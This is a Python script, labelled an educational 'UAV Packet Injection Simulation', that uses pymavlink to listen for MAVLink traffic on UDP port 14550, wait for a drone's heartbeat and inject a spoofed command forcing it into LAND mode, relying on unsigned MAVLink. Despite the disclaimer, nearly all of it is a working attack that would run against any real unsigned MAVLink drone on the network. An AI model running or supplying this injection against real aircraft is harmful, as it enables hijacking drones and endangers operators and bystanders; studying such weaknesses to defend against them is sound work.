#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
================================================================================
DISCLAIMER: This script is created for educational and authorized research 
purposes only. Unauthorized exploitation of UAV systems is strictly illegal.
================================================================================
Project: UAV Packet Injection Simulation
Target Protocol: MAVLink v2
"""

from pymavlink import mavutil
import time

print("--- UAV CYBER ATTACK SIMULATION STARTED ---")
print("Listening to the network, searching for MAVLink packets...")

# Listen to the incoming UDP broadcast on port 14550 (All interfaces)
master = mavutil.mavlink_connection('udpin:0.0.0.0:14550')

# Wait for the first heartbeat from the drone to identify system/component IDs
print("Waiting for target UAV heartbeat...")
master.wait_heartbeat()
print(f"TARGET FOUND! [System ID: {master.target_system}, Component ID: {master.target_component}]")

# Tiny delay for realism
time.sleep(2)

print("\n[ATTACK] Injecting spoofed 'LAND' mode command into the target drone...")

# Force the drone to change its mode to LAND (Mode ID: 9 for ArduCopter)
# Since default MAVLink has no signing, it will accept this blindly.
master.mav.set_mode_send(
    master.target_system,
    mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
    9 # 9 = LAND mode
)

print("[SUCCESS] Command injected successfully. Monitor the drone on the simulation screen!")
